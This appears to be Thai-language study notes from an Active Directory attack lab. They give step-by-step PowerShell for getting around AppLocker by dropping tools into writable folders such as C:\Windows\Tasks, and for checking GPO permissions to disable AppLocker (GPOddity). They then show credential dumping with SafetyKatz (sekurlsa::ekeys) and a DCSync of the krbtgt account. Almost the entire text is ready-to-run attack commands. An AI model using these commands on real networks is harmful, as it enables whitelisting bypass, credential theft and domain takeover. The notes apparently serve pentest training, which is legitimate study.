เช็ค CLM
```powershell
$ExecutionContext.SessionState.LanguageMode
```
### แก้ AppLocker วิธีที่ 1 — หาช่องโหว่ใน Rules

```powershell
# เช็ค AppLocker Policy
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

# หาโฟลเดอร์ที่ User เขียนได้แต่ AppLocker ลืมบล็อก
# โฟลเดอร์ที่มักหลุดเสมอ
Get-ChildItem "C:\Windows\Tasks" 
Get-ChildItem "C:\Windows\Temp"

# ทดสอบว่าเขียนได้จริงไหม
echo "test" > C:\Windows\Tasks\test.txt
```

ถ้าเขียนได้ → Copy เครื่องมือไปไว้ที่นั่น

```powershell
# Copy SafetyKatz ไปไว้ในโฟลเดอร์ช่องโหว่
Copy-Item C:\AD\Tools\SafetyKatz.exe C:\Windows\Tasks\SafetyKatz.exe

# รันจากที่นั่น
C:\Windows\Tasks\SafetyKatz.exe "sekurlsa::ekeys" "exit"
```

---

### แก้ AppLocker วิธีที่ 2 — แก้ GPO ปิด AppLocker (GPOddity)

```powershell
# Step 1 — หา GPO ที่คุม dcorp-adminsrv
Get-DomainComputer -Identity dcorp-adminsrv | 
    select distinguishedname

# หา OU
Get-DomainOU | 
    Where-Object {$_.distinguishedname -match "adminsrv"}

# หา GPO ที่ Link กับ OU นั้น
Get-DomainGPO -Identity "{GUID}"

# Step 2 — เช็คว่าเราแก้ GPO ได้ไหม
Get-DomainObjectAcl -Identity "{GUID}" -ResolveGUIDs | 
    Where-Object {
        $_.SecurityIdentifier -match (Get-DomainUser studentX).objectsid
    }
```

ถ้ามีสิทธิ์ → ทำตามขั้นตอน GPOddity ที่สอนไปก่อนหน้า

---

### Step 4 — ดึง DA Credentials จาก dcorp-adminsrv

หลังจากแก้ AppLocker ได้แล้ว

```powershell
# ดึง Credentials ทั้งหมด
C:\Windows\Tasks\SafetyKatz.exe "sekurlsa::ekeys" "exit"

# หรือ DCSync ถ้ามีสิทธิ์พอ
C:\Windows\Tasks\SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"
```
